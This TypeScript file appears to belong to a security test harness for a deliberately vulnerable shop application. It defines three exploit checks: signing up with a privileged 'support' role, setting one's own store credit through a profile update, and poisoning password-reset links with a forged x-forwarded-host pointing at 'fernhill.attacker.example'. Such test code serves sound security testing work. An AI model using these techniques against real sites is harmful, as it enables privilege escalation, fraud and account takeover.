import type { Hole } from '../../support/types.ts';
import { customer } from './orders.ts';

const roleAtSignup: Hole = {
  id: 'shop-04',
  async exploit(target) {
    const visitor = target.visitor();
    const account = { email: 'eve@mail.example', name: 'Eve', password: 'long enough' };
    await visitor.json('POST', '/api/signup', { ...account, role: 'support' });
    return (await visitor.get('/api/support/customers/2')).status === 200;
  },
};

const creditInProfile: Hole = {
  id: 'shop-08',
  async exploit(target) {
    const buyer = await customer(target, 6);
    await buyer.json('PATCH', '/api/account', { name: 'Customer 6', creditCents: 500_000 });
    return (await buyer.get('/api/account')).json?.credit_cents === 500_000;
  },
};

const resetLinkHost: Hole = {
  id: 'shop-11',
  async exploit(target) {
    await target
      .visitor()
      .json(
        'POST',
        '/api/password/forgot',
        { email: 'customer7@mail.example' },
        { 'x-forwarded-host': 'fernhill.attacker.example' },
      );
    return target.mails().some((text) => text.startsWith('https://fernhill.attacker.example/'));
  },
};

export const ACCOUNTS: Hole[] = [roleAtSignup, creditInProfile, resetLinkHost];
